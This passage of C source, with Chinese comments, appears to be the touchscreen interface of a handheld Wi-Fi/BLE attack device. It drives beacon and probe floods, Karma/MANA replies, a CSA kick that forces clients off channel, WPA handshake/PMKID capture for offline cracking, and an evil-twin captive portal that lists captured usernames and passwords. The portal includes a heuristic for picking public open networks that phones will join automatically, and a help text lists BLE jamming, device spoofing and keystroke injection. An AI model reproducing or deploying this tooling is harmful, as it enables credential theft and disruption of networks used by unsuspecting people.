    lv_label_set_long_mode(s_flood_live_lbl, LV_LABEL_LONG_WRAP);
    lv_obj_set_pos(s_flood_live_lbl, 10, 212);

    tb_flood_refresh_cfg();
}

static void tb_refresh_flood(void)
{
    uint32_t ok = 0, fail = 0;
    uint8_t ch = 0;
    div_atk_stats(&ok, &fail, &ch);

    if (!div_atk_running()) {
        if (s_flood_live_lbl) lv_label_set_text(s_flood_live_lbl, "idle");
        return;
    }

    uint32_t pps = div_atk_pps_now();
    uint16_t cfg_pps = 0;
    int cfg_n = 0;
    uint8_t cfg_ch = 0;
    div_atk_get_cfg(&cfg_pps, &cfg_n, &cfg_ch);

    if (s_flood_live_lbl) {
        lv_label_set_text_fmt(s_flood_live_lbl,
            "live %lu pps   set %u\n"
            "ok %lu  fail %lu\n"
            "ssid %d  ch %u",
            (unsigned long)pps, (unsigned)cfg_pps,
            (unsigned long)ok, (unsigned long)fail,
            cfg_n, (unsigned)ch);
    }
    atk_statusf("%s  %lu pps", s_flood_is_beacon ? "BEACON" : "PROBE",
                (unsigned long)pps);
}

/* ---- packet monitor ---- */

static void tb_mon_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf(div_mon_start() ? "MONITOR RUNNING  ch hop 1-13" : "START FAILED");
}

static void tb_mon_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_mon_stop();
    atk_statusf("MONITOR STOPPED");
}

static void tb_mon_save_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    /* 首次挂载可能会格式化整片（约 30 秒），放后台做，这里只提示别卡界面 */
    if (!div_store_mounted()) {
        atk_statusf("STORAGE FORMATTING, WAIT...");
        div_store_init_async();
        return;
    }
    char path[64] = {0};
    if (div_mon_save_pcap(path, sizeof(path))) {
        atk_statusf("SAVED %s", path + 8);
    } else {
        atk_statusf("SAVE FAILED (no storage)");
    }
}

static void tb_build_mon(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 62, 30, "START", COL_ACCENT, tb_mon_start_cb);
    tb_button(s_tool_body, 76, 56, 62, 30, "STOP", COL_TEXT, tb_mon_stop_cb);
    tb_button(s_tool_body, 144, 56, 88, 30, "SAVE PCAP", COL_WARN, tb_mon_save_cb);

    atk_rows_create(96, 34, 6, false);
}

static void tb_refresh_mon(void)
{
    div_mon_stats_t st;
    div_mon_get(&st);

    /* captured 是"总共收到多少帧"，但环形缓冲只留得住 192 帧。
     * 直接显示总数会让人以为存了那么多，导出来才发现只有 192。
     * 所以显示成 min(total, 192)/192 的形式。 */
    unsigned long keep = (unsigned long)st.captured;
    if (keep > 192) keep = 192;

    atk_statusf("%s  CH%u  cap:%lu/192", st.running ? "RUN" : "STOP",
                (unsigned)st.channel, keep);

    char b0[24], b1[24];
    snprintf(b0, sizeof(b0), "MGMT %lu", (unsigned long)st.mgmt);
    snprintf(b1, sizeof(b1), "CTRL %lu", (unsigned long)st.ctrl);
    if (s_atk_l0[0]) { lv_label_set_text(s_atk_l0[0], "MGMT / CTRL / DATA"); 
        snprintf(b0, sizeof(b0), "%lu/%lu/%lu", (unsigned long)st.mgmt,
                 (unsigned long)st.ctrl, (unsigned long)st.data);
        lv_label_set_text(s_atk_l1[0], b0); }
    if (s_atk_l0[1]) { lv_label_set_text(s_atk_l0[1], "BEACON"); 
        snprintf(b0, sizeof(b0), "%lu", (unsigned long)st.beacon); 
        lv_label_set_text(s_atk_l1[1], b0); }
    if (s_atk_l0[2]) { lv_label_set_text(s_atk_l0[2], "PROBE REQ"); 
        snprintf(b0, sizeof(b0), "%lu", (unsigned long)st.probe_req); 
        lv_label_set_text(s_atk_l1[2], b0); }
    if (s_atk_l0[3]) { lv_label_set_text(s_atk_l0[3], "DEAUTH"); 
        snprintf(b0, sizeof(b0), "%lu", (unsigned long)st.deauth); 
        lv_label_set_text(s_atk_l1[3], b0); }
    if (s_atk_l0[4]) { lv_label_set_text(s_atk_l0[4], "ASSOC"); 
        snprintf(b0, sizeof(b0), "%lu", (unsigned long)st.assoc); 
        lv_label_set_text(s_atk_l1[4], b0); }
    if (s_atk_l0[5]) { lv_label_set_text(s_atk_l0[5], "CHANNEL"); 
        snprintf(b0, sizeof(b0), "%u", (unsigned)st.channel); 
        lv_label_set_text(s_atk_l1[5], b0); }

    for (int i = 0; i < 6 && s_atk_rows[i]; i++) lv_obj_clear_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
    div_mon_tick();
}

/* ---- hidden SSID revealer ---- */

static void tb_hidden_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf(div_hidden_start() ? "CLONE + SNIFF RUNNING" : "NO HIDDEN AP");
}

static void tb_hidden_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_hidden_stop();
    atk_statusf("STOPPED");
}

static void tb_build_hidden(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 84, 30, "REVEAL", COL_DANGER, tb_hidden_start_cb);
    tb_button(s_tool_body, 98, 56, 84, 30, "STOP", COL_TEXT, tb_hidden_stop_cb);

    atk_rows_create(96, 34, 4, false);
}

static void tb_refresh_hidden(void)
{
    div_hidden_t list[4];
    int n = div_hidden_results(list, 4);

    atk_statusf("%s  tx:%lu  found:%d",
                div_hidden_running() ? "SNIFFING" : "STOP",
                (unsigned long)div_hidden_deauths(), n);

    for (int i = 0; i < 4 && s_atk_rows[i]; i++) {
        if (i >= n) {
            lv_obj_add_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
            continue;
        }
        lv_obj_clear_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), list[i].ssid);
        lv_label_set_text(s_atk_l0[i], disp);
        char info[24];
        snprintf(info, sizeof(info), "CH%u  %02X:%02X", (unsigned)list[i].channel,
                 list[i].bssid[4], list[i].bssid[5]);
        lv_label_set_text(s_atk_l1[i], info);
    }
}

/* ---- Karma ---- */

#define KARMA_ROWS 5

static void tb_karma_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    /* 同时启动 MANA：主动用探测响应应答，而不只是被动记录 */
    bool ok = div_karma_start();
    if (ok) div_mana_start();
    atk_statusf(ok ? "MANA ACTIVE  replying" : "START FAILED");
}

static void tb_karma_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_karma_stop();
    div_mana_stop();
    atk_statusf("STOPPED");
}

/* 点列表里的一行 = 把那个名字设成门户 SSID，然后直接跳到门户页。
 * KARMA 听到的名字说明"附近有人记得这个网络"，正是开门户最佳的目标，
 * 省得手抄一遍再跑去门户页输入。 */
static void tb_karma_row_cb(lv_event_t *e)
{
    int idx = (int)(intptr_t)lv_event_get_user_data(e);

    char list[KARMA_ROWS][33];
    int n = div_karma_ssids(list, KARMA_ROWS);
    if (idx < 0 || idx >= n) return;

    if (!div_portal_set_ssid(list[idx])) {
        atk_statusf("SSID REJECTED");
        return;
    }

    /* 跳页之前把接收停掉，把射频让给门户 */
    div_karma_stop();
    div_mana_stop();

    tb_open_tool(TB_PORTAL);
}

static void tb_build_karma(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 84, 30, "START", COL_DANGER, tb_karma_start_cb);
    tb_button(s_tool_body, 98, 56, 84, 30, "STOP", COL_TEXT, tb_karma_stop_cb);

    atk_rows_create(96, 34, KARMA_ROWS, false);

    /* atk_rows_create 里行本身已经带 CLICKABLE，这里补上自己的回调 */
    for (int i = 0; i < KARMA_ROWS && s_atk_rows[i]; i++) {
        lv_obj_add_event_cb(s_atk_rows[i], tb_karma_row_cb, LV_EVENT_CLICKED,
                            (void *)(intptr_t)i);
    }
}

static void tb_refresh_karma(void)
{
    char list[KARMA_ROWS][33];
    int n = div_karma_ssids(list, KARMA_ROWS);

    atk_statusf("%s  p:%lu s:%d tx:%lu",
                div_karma_running() ? (div_mana_running() ? "MANA" : "KARMA") : "STOP",
                (unsigned long)div_karma_probes(), n,
                (unsigned long)div_mana_sent());

    for (int i = 0; i < KARMA_ROWS && s_atk_rows[i]; i++) {
        if (i >= n) {
            lv_obj_add_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
            continue;
        }
        lv_obj_clear_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), list[i]);
        lv_label_set_text(s_atk_l0[i], disp);
        lv_label_set_text(s_atk_l1[i], "TAP -> AP");
    }
    div_karma_tick();
}

/* ---- captive portal ---- */

#define PORTAL_ROWS 5
/* 扫描结果里最多列几个候选。只有开放网络才有意义 --
 * 手机保存过 WPA 密码的网络，同名开放 AP 是不会自动连的。 */
#define PORTAL_PICK_MAX 5

static lv_obj_t *s_portal_info;
static lv_obj_t *s_portal_cap_n;
static lv_obj_t *s_portal_rows[PORTAL_ROWS];
static char s_portal_pick[PORTAL_PICK_MAX][33];
static int  s_portal_pick_n;
static bool s_portal_picking;      /* 下半区当前显示候选列表而不是捕获记录 */

/* 列表行色：一行一个颜色，用颜色区分条目，不再编号。
 * 抓到的第一笔永远在最上面（红色），往下依次递减。 */
static const uint32_t k_portal_row_col[PORTAL_ROWS] = {
    0xE03B3B,   /* 红 */
    0xE87B2C,   /* 橙 */
    0xE0A81E,   /* 琥珀 */
    0x14B5A5,   /* 青 */
    0x1F7BE0,   /* 蓝 */
};

/* 有内容 = 实色底 + 白字；空行 = 透明底 + 灰字 */
static void portal_row_paint(int i, bool filled)
{
    if (i < 0 || i >= PORTAL_ROWS || s_portal_rows[i] == NULL) return;

    lv_obj_set_style_bg_opa(s_portal_rows[i], filled ? LV_OPA_COVER : LV_OPA_TRANSP, 0);
    if (filled) {
        lv_obj_set_style_bg_color(s_portal_rows[i],
                                  lv_color_hex(k_portal_row_col[i]), 0);
        lv_obj_set_style_text_color(s_portal_rows[i], lv_color_hex(0xFFFFFF), 0);
    } else {
        lv_obj_set_style_text_color(s_portal_rows[i], lv_color_hex(COL_MUTED), 0);
    }
}

/* 扫描候选的临时数组，放静态区 -- 32 条接近 1.4KB，别压主循环的栈 */
typedef struct {
    char   ssid[33];
    int    score;
    int    count;      /* 同名 AP 有几个（连锁店/校园部署 → 连过的人多） */
    int8_t rssi;
} portal_cand_t;
static portal_cand_t s_portal_cand[DIV_ATK_MAX_AP];

static void tb_refresh_portal(void);
static void tb_portal_pick_cb(lv_event_t *e);

static void tb_portal_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_store_init();
    if (div_portal_start(NULL)) {
        atk_statusf("AP UP: %s", div_portal_ssid());
    } else {
        atk_statusf("START FAILED");
    }
}

static void tb_portal_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_portal_stop();
    atk_statusf("STOPPED");
}

/* 键盘回调：存进 NVS，门户开着的话 div_portal_set_ssid 会当场改名 */
static void tb_portal_ssid_done(const char *text)
{
    if (div_portal_set_ssid(text)) {
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), div_portal_ssid());
        atk_statusf("SSID -> %s", disp);
    } else {
        atk_statusf("SSID REJECTED (1-32 bytes)");
    }
    tb_refresh_portal();
}

static void tb_portal_ssid_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    ui_app_prompt_text(div_portal_ssid(), 32, tb_portal_ssid_done);
}

/* 名字末尾是不是 "分隔符 + 4 位十六进制" -- 家用路由器的默认 SSID 特征：
 *   TP-LINK_3F2A / HUAWEI-9C3D / CMCC-1A2B / Xiaomi_A1B2
 * 这种名字基本没人会保存，占了候选位就是浪费。 */
static bool tb_ssid_mac_suffix(const char *s)
{
    size_t n = strlen(s);
    if (n < 5) return false;

    for (int i = 0; i < 4; i++) {
        if (isxdigit((unsigned char)s[n - 4 + i]) == 0) return false;
    }
    char sep = s[n - 5];
    return (sep == '-' || sep == '_' || sep == ' ');
}

/* 给候选打分：越高越像"公共场所、很多人都存过"的开放网络。
 * 纯启发式 -- 我们看不到周围手机里存了什么，只能从名字猜。
 * 返回 -1 表示直接排除（家用路由器特征）。 */
static int tb_open_score(const char *ssid, int same_count, int8_t rssi)
{
    /* 品牌 + MAC 后缀：家用路由器，排除 */
    if (tb_ssid_mac_suffix(ssid)) return -1;

    char low[33];
    size_t n = strlen(ssid);
    if (n > 32) n = 32;
    for (size_t i = 0; i < n; i++) low[i] = (char)tolower((unsigned char)ssid[i]);
    low[n] = '\0';

    int score = 0;

    /* 公共场所关键词 */
    static const char *const pub_words[] = {
        "free", "public", "guest", "airport", "hotel", "cafe", "coffee",
        "starbucks", "campus", "edu", "school", "library", "mall",
        "station", "lounge", "lobby", "plaza", "welcome",
    };
    for (size_t i = 0; i < sizeof(pub_words) / sizeof(pub_words[0]); i++) {
        if (strstr(low, pub_words[i]) != NULL) { score += 60; break; }
    }

    /* 运营商公共热点 */
    static const char *const carrier[] = {
        "cmcc", "chinanet", "chinaunicom", "i-china", "16wifi",
    };
    for (size_t i = 0; i < sizeof(carrier) / sizeof(carrier[0]); i++) {
        if (strstr(low, carrier[i]) != NULL) { score += 50; break; }
    }

    /* 泛化的 wifi 字样 -- 加分但要少得多，家用网络也常带 */
    if (strstr(low, "wifi") || strstr(low, "wi-fi") || strstr(low, "wlan")) {
        score += 15;
    }

    /* 同一个名字被多个 AP 广播 → 连锁店 / 校园大范围部署，连过的人多 */
    if (same_count > 1) {
        int bonus = (same_count - 1) * 15;
        score += (bonus > 45) ? 45 : bonus;
    }

    /* 信号稍强的加分（附近的人更可能在用） */
    if (rssi > -50) score += 10;
    else if (rssi > -70) score += 5;

    return score;
}

/* 扫描附近 AP，只留**开放**且名字可见的，列出来让用户点。
 *
 * 为什么只要开放网络：手机保存过 WPA 密码的网络，遇到同名但是开放的假 AP
 * 会判定"安全类型不匹配"，不会自动连。只有原本就存成开放网络的
 * （校园网、咖啡厅、机场那种网页认证的）才会自动连上来。 */
static void tb_portal_scan_cb(lv_event_t *e)
{
    LV_UNUSED(e);

    /* 扫描要独占射频，门户先停掉；选完名字再按 START 起来 */
    if (div_portal_running()) div_portal_stop();

    atk_statusf("SCANNING...");
    lv_refr_now(NULL);

    div_ap_t aps[DIV_ATK_MAX_AP];
    int n = div_atk_scan_aps(aps, DIV_ATK_MAX_AP);

    /* 同名的合并成一个候选，顺便数一下有几个 AP 在广播它 */
    portal_cand_t *cand = s_portal_cand;
    int cn = 0;

    for (int i = 0; i < n; i++) {
        if (aps[i].auth != WIFI_AUTH_OPEN) continue;
        if (aps[i].ssid[0] == '\0') continue;

        int found = -1;
        for (int j = 0; j < cn; j++) {
            if (strcmp(cand[j].ssid, aps[i].ssid) == 0) { found = j; break; }
        }
        if (found >= 0) {
            cand[found].count++;
            if (aps[i].rssi > cand[found].rssi) cand[found].rssi = aps[i].rssi;
            continue;
        }
        if (cn >= DIV_ATK_MAX_AP) continue;

        snprintf(cand[cn].ssid, sizeof(cand[cn].ssid), "%.32s", aps[i].ssid);
        cand[cn].count = 1;
        cand[cn].rssi = aps[i].rssi;
        cand[cn].score = 0;
        cn++;
    }

    /* 打分，顺手把家用路由器剔掉（挤掉它们是为了不占前 5 个名额） */
    int kept = 0;
    for (int i = 0; i < cn; i++) {
        int s = tb_open_score(cand[i].ssid, cand[i].count, cand[i].rssi);
        if (s < 0) continue;
        cand[kept] = cand[i];
        cand[kept].score = s;
        kept++;
    }
    cn = kept;

    /* 分数高的排前面，同分看信号强度 */
    for (int i = 1; i < cn; i++) {
        portal_cand_t key = cand[i];
        int j = i - 1;
        while (j >= 0 && (cand[j].score < key.score ||
                          (cand[j].score == key.score && cand[j].rssi < key.rssi))) {
            cand[j + 1] = cand[j];
            j--;
        }
        cand[j + 1] = key;
    }

    s_portal_pick_n = (cn > PORTAL_PICK_MAX) ? PORTAL_PICK_MAX : cn;
    for (int i = 0; i < s_portal_pick_n; i++) {
        snprintf(s_portal_pick[i], sizeof(s_portal_pick[0]), "%.32s", cand[i].ssid);
    }

    s_portal_picking = (s_portal_pick_n > 0);
    tb_refresh_portal();

    if (s_portal_pick_n > 0) {
        atk_statusf("PICK ONE (%d open)", s_portal_pick_n);
    } else {
        atk_statusf("NO OPEN NETWORK");
    }
}

static void tb_portal_pick_cb(lv_event_t *e)
{
    int idx = (int)(intptr_t)lv_event_get_user_data(e);
    if (!s_portal_picking || idx < 0 || idx >= s_portal_pick_n) return;

    if (div_portal_set_ssid(s_portal_pick[idx])) {
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), div_portal_ssid());
        atk_statusf("SSID -> %s  press START", disp);
    } else {
        atk_statusf("SSID REJECTED");
    }
    s_portal_picking = false;
    tb_refresh_portal();
}

static void tb_build_portal(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    /* 四个按钮做等宽：原来是 52/44/44/72，宽度不齐看着别扭 */
    tb_button(s_tool_body, 8, 56, 52, 30, "START", COL_DANGER, tb_portal_start_cb);
    tb_button(s_tool_body, 65, 56, 52, 30, "STOP", COL_TEXT, tb_portal_stop_cb);
    tb_button(s_tool_body, 122, 56, 52, 30, "SET", COL_ACCENT, tb_portal_ssid_cb);
    tb_button(s_tool_body, 179, 56, 52, 30, "SCAN", COL_WARN, tb_portal_scan_cb);

    /* 上半：当前 SSID 与探测摘要 */
    lv_obj_t *info = tb_box(s_tool_body, 8, 92, SCR_W - 16, 58, 8, 0x0D0D0D,
                            LV_OPA_COVER, COL_LINE, 1);
    lv_obj_set_style_pad_all(info, 8, 0);
    s_portal_info = tb_label(info, "", COL_TEXT, f_small);
    lv_obj_set_width(s_portal_info, 200);
    lv_label_set_long_mode(s_portal_info, LV_LABEL_LONG_DOT);
    lv_obj_set_pos(s_portal_info, 0, 0);

    /* 下半：页面提交上来的账号密码，最新在最上面 */
    lv_obj_t *cap = tb_box(s_tool_body, 8, 156, SCR_W - 16, 130, 8, 0x0D0D0D,
                           LV_OPA_COVER, COL_LINE, 1);
    lv_obj_set_style_pad_all(cap, 8, 0);

    s_portal_cap_n = tb_label(cap, "CAPTURED", COL_ACCENT, f_small);
    lv_obj_set_pos(s_portal_cap_n, 0, 0);

    for (int i = 0; i < PORTAL_ROWS; i++) {
        /* 14px 字体：行宽只有 200px，16px 放不下「账号 / 密码」 */
        s_portal_rows[i] = tb_label(cap, "", COL_TEXT, f_tiny);
        /* 整行做成实色条：背景色由 tb_refresh_portal 按行号赋，
         * 空行背景透明。文字固定白色，靠背景区分行，不再编号。 */
        lv_obj_set_size(s_portal_rows[i], 206, 17);
        lv_obj_set_style_bg_opa(s_portal_rows[i], LV_OPA_TRANSP, 0);
        lv_obj_set_style_radius(s_portal_rows[i], 5, 0);
        lv_obj_set_style_pad_left(s_portal_rows[i], 8, 0);
        lv_obj_set_style_pad_ver(s_portal_rows[i], 0, 0);
        lv_obj_set_style_text_color(s_portal_rows[i], lv_color_hex(0xFFFFFF), 0);
        lv_label_set_long_mode(s_portal_rows[i], LV_LABEL_LONG_DOT);
        lv_obj_set_pos(s_portal_rows[i], 0, 20 + i * 19);
        /* 点一行 = 选中那个开放网络当门户名 */
        lv_obj_add_flag(s_portal_rows[i], LV_OBJ_FLAG_CLICKABLE);
        lv_obj_set_ext_click_area(s_portal_rows[i], 6);
        lv_obj_add_event_cb(s_portal_rows[i], tb_portal_pick_cb, LV_EVENT_CLICKED,
                            (void *)(intptr_t)i);
    }

    s_portal_pick_n = 0;
    s_portal_picking = false;

    tb_refresh_portal();
}

static void tb_refresh_portal(void)
{
    if (s_portal_info != NULL) {
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), div_portal_ssid());
        lv_label_set_text_fmt(s_portal_info,
            "SSID  %s (open)\n"
            "DNS all -> 192.168.4.1\n"
            "DHCP opt114 pushes portal",
            disp);
    }

    if (s_portal_rows[0] != NULL) {
        if (s_portal_picking) {
            /* 下半区临时切换成"开放网络候选"，点一行就选中 */
            if (s_portal_cap_n != NULL) {
                lv_label_set_text_fmt(s_portal_cap_n, "OPEN %d  BEST FIRST",
                                      s_portal_pick_n);
            }
            for (int i = 0; i < PORTAL_ROWS; i++) {
                if (i >= s_portal_pick_n) {
                    lv_label_set_text(s_portal_rows[i], "");
                    portal_row_paint(i, false);
                    continue;
                }
                char disp[40];
                tb_ssid_text(disp, sizeof(disp), s_portal_pick[i]);
                lv_label_set_text_fmt(s_portal_rows[i], "%s", disp);
                portal_row_paint(i, true);
            }
        } else {
            if (s_portal_cap_n != NULL) {
                lv_label_set_text_fmt(s_portal_cap_n, "CAPTURED %lu",
                                      (unsigned long)div_portal_submits());
            }

            /* static：这段跑在 LVGL 主循环里，别往栈上再压 400 字节 */
            static div_portal_hit_t h[PORTAL_ROWS];
            int n = div_portal_recent(h, PORTAL_ROWS);

            for (int i = 0; i < PORTAL_ROWS; i++) {
                if (i >= n) {
                    lv_label_set_text(s_portal_rows[i],
                                      (i == 0 && n == 0) ? "-- none yet --" : "");
                    portal_row_paint(i, false);
                } else if (h[i].pass[0] != '\0') {
                    /* 不再预先把字段截到 15 字符，交给行宽和 LV_LABEL_LONG_DOT
                     * 去截：能放下多少显示多少，放不下末尾自动变省略号。 */
                    lv_label_set_text_fmt(s_portal_rows[i], "%s / %s",
                                          h[i].user, h[i].pass);
                    portal_row_paint(i, true);
                } else {
                    lv_label_set_text_fmt(s_portal_rows[i], "%s", h[i].user);
                    portal_row_paint(i, true);
                }
            }
        }
    }

    if (s_portal_picking) {
        atk_statusf("PICK ONE (%d open)", s_portal_pick_n);
    } else {
        atk_statusf("%s  clients:%d  hits:%lu",
                    div_portal_running() ? "PORTAL UP" : "STOP",
                    div_portal_clients(), (unsigned long)div_portal_hits());
    }
}

/* ---------------- CSA 信道切换攻击 ---------------- */

static void tb_csa_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    if (s_ap_sel < 0 || s_ap_sel >= s_ap_n) {
        atk_statusf("PRESS SCAN / TAP AN AP FIRST");
        return;
    }

    /* 把客户端赶到离目标信道最远的那个信道：低信道赶去 13，高信道赶去 1 */
    uint8_t ap_ch = s_aps[s_ap_sel].channel;
    uint8_t kick_ch = (ap_ch <= 6) ? 13 : 1;
    /* 能力位要跟目标 AP 对上：开放网络不能声明加密 */
    bool privacy = (s_aps[s_ap_sel].auth != WIFI_AUTH_OPEN);

    div_atk_set_channel(ap_ch);
    /* 速率拉满：CSA 帧约 90 字节，空口上限大概 830 fps，取 800。
     * 其中 4/5 是信标（唯一真正有效的路径）。 */
    if (div_atk_csa_start(s_aps[s_ap_sel].bssid, s_aps[s_ap_sel].ssid,
                          kick_ch, 800, privacy)) {
        atk_statusf("CSA KICK  CH%u -> CH%u", (unsigned)ap_ch, (unsigned)kick_ch);
    } else {
        atk_statusf("START FAILED");
    }
}

static void tb_csa_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_atk_stop_all();
    atk_statusf("STOPPED");
}

static void tb_build_csa(void)
{
    /* 必须显示当前目标：原来写死一句 "SELECT AP ON CLONE PAGE"，
     * 用户已经在 CLONE 页选好目标后进来仍然看到这句，会以为没选上。 */
    s_atk_status = tb_label(s_tool_body, "", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);
    if (s_ap_sel >= 0 && s_ap_sel < s_ap_n) {
        char b[64];
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), s_aps[s_ap_sel].ssid);
        snprintf(b, sizeof(b), "TARGET: %s  CH%u",
                 s_aps[s_ap_sel].ssid[0] ? disp : "<hidden>",
                 (unsigned)s_aps[s_ap_sel].channel);
        lv_label_set_text(s_atk_status, b);
    } else {
        lv_label_set_text(s_atk_status, "NO TARGET - PRESS SCAN");
    }

    /* 本页自带 SCAN：扫完自动选中最强 AP */
    tb_button(s_tool_body, 8, 56, 68, 30, "SCAN", COL_ACCENT, tb_scan_cb);
    tb_button(s_tool_body, 82, 56, 68, 30, "KICK", COL_DANGER, tb_csa_start_cb);
    tb_button(s_tool_body, 156, 56, 76, 30, "STOP", COL_TEXT, tb_csa_stop_cb);

    /* 可点击的 AP 列表：原来这里是一块纯说明文字，扫完根本没法换目标。
     * 用 selectable=true 建行，tb_ap_row_cb 会把点击同步到 s_ap_sel。 */
    atk_rows_create(96, 34, 5, true);
    tb_ap_rows_fill();
}

static void tb_refresh_csa(void)
{
    uint32_t ok = 0, fail = 0;
    uint8_t ch = 0;
    div_atk_stats(&ok, &fail, &ch);
    if (!div_atk_running()) return;
    atk_statusf("CSA TX %lu/%lu  CH%u", (unsigned long)ok, (unsigned long)fail,
                (unsigned)ch);
}

/* ---------------- WPA 握手 / PMKID 抓取 ---------------- */

static void tb_capture_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_crack_start();
    atk_statusf("CAPTURING (passive)");
}

static void tb_capture_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_crack_stop();
    atk_statusf("STOPPED  pmkid:%d hs:%d",
                div_crack_pmkid_count(), div_crack_hs_count());
}

static void tb_capture_save_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    if (!div_store_mounted()) {
        atk_statusf("STORAGE FORMATTING, WAIT...");
        div_store_init_async();
        return;
    }
    char path[64] = {0};
    if (div_crack_save(path, sizeof(path))) {
        atk_statusf("SAVED %s", path + 8);
    } else {
        atk_statusf("NOTHING TO SAVE");
    }
}

static void tb_build_capture(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 68, 30, "START", COL_ACCENT, tb_capture_start_cb);
    tb_button(s_tool_body, 82, 56, 68, 30, "STOP", COL_TEXT, tb_capture_stop_cb);
    tb_button(s_tool_body, 156, 56, 76, 30, "SAVE", COL_DANGER, tb_capture_save_cb);
}

static void tb_refresh_capture(void)
{
    atk_statusf("%s  pmkid:%d hs:%d",
                div_crack_running() ? "CAPTURING" : "STOP",
                div_crack_pmkid_count(), div_crack_hs_count());
}

/* ---------------- 内置说明书 ---------------- */

/* 设备内置速查手册。放在 flash 的 const 段，不占 RAM。
 * 屏幕只有 240x300，所以每行控制在 26 个字符以内，靠上下滑动阅读。 */
static const char *const k_help_text =
    "QUICK START\n"
    "Gear > TOOLS opens this kit.\n"
    "Tap < or swipe right to go\n"
    "back one screen.\n"
    "\n"
    "--- PASSIVE (safe) ---\n"
    "MONITOR\n"
    "  Capture all 2.4G frames.\n"
    "  SAVE writes a .pcap file\n"
    "  you can open in Wireshark.\n"
    "CLIENTS\n"
    "  List devices on one AP.\n"
    "  SCAN right there picks it.\n"
    "BLE SCAN\n"
    "  Passive BT device list.\n"
    "  ACTIVE also asks for\n"
    "  scan responses (names).\n"
    "SKIMMER\n"
    "  Hunt CARD SKIMMERS: a\n"
    "  BLE serial module left\n"
    "  on its factory name\n"
    "  (HM-10, JDY-, CC2541).\n"
    "  Not for cameras.\n"
    "WPA CAP\n"
    "  Grab PMKID or handshake.\n"
    "  SAVE exports hashcat\n"
    "  22000 format.\n"
    "  It cannot crack; the\n"
    "  file goes to a PC.\n"
    "\n"
    "--- WIFI ACTIVE ---\n"
    "CLONE\n"
    "  Copy one AP identity and\n"
    "  break its clients. This is\n"
    "  the strongest tool here.\n"
    "BEACON\n"
    "  8 decoy SSIDs, hops 1-13.\n"
    "PROBE\n"
    "  Fake client probes.\n"
    "HIDDEN\n"
    "  Reveal hidden SSID by\n"
    "  luring clients to rejoin.\n"
    "KARMA\n"
    "  Learn probed SSIDs and\n"
    "  answer them (MANA).\n"
    "PORTAL\n"
    "  Free_WiFi login page.\n"
    "  Phone connects, page pops.\n"
    "CSA\n"
    "  Channel switch action.\n"
    "  Old clients only, modern\n"
    "  ones ignore it.\n"
    "\n"
    "--- BLE ACTIVE ---\n"
    "BLE JAM\n"
    "  Flood advertising 20ms.\n"
    "BLE SPOOF\n"
    "  Fake Apple / AirTag.\n"
    "BLE DUCKY\n"
    "  HID keyboard, types the\n"
    "  script in /spiffs/ducky.\n"
    "\n"
    "NOTES\n"
    "BLE pages release WiFi\n"
    "first, a 0.3s pause is ok.\n"
    "Deauth is blocked by the\n"
    "driver, CLONE replaces it.\n"
    "\n"
    "Authorized testing only.\n";

static void tb_build_help(void)
{
    /* 独立滚动容器：tb_box 默认关闭滚动，这里显式打开 */
    lv_obj_t *box = tb_box(s_tool_body, 0, 0, SCR_W, UI_USABLE_H - HDR_H, 0,
                           COL_BG, LV_OPA_COVER, COL_BG, 0);
    lv_obj_add_flag(box, LV_OBJ_FLAG_SCROLLABLE);
    lv_obj_set_scroll_dir(box, LV_DIR_VER);
    lv_obj_set_style_pad_all(box, 8, 0);

    lv_obj_t *l = tb_label(box, k_help_text, COL_TEXT, f_small);
    lv_obj_set_width(l, SCR_W - 24);
    lv_label_set_long_mode(l, LV_LABEL_LONG_WRAP);
    lv_obj_set_style_text_line_space(l, 2, 0);
    lv_obj_set_pos(l, 0, 0);
}

/* ---------------- BLE tools ---------------- */

static void tb_ble_scan_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf(div_ble_scan_start() ? "SCANNING (passive)" : "BLE NOT AVAILABLE");
}

/* 主动扫描：会发扫描请求，能拿到只放在 scan response 里的设备名。
 * 代价是对面的设备能看到有人在扫它。 */
static void tb_ble_scan_active_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf(div_ble_scan_start_ex(true) ? "SCANNING (active)" : "BLE NOT AVAILABLE");
}

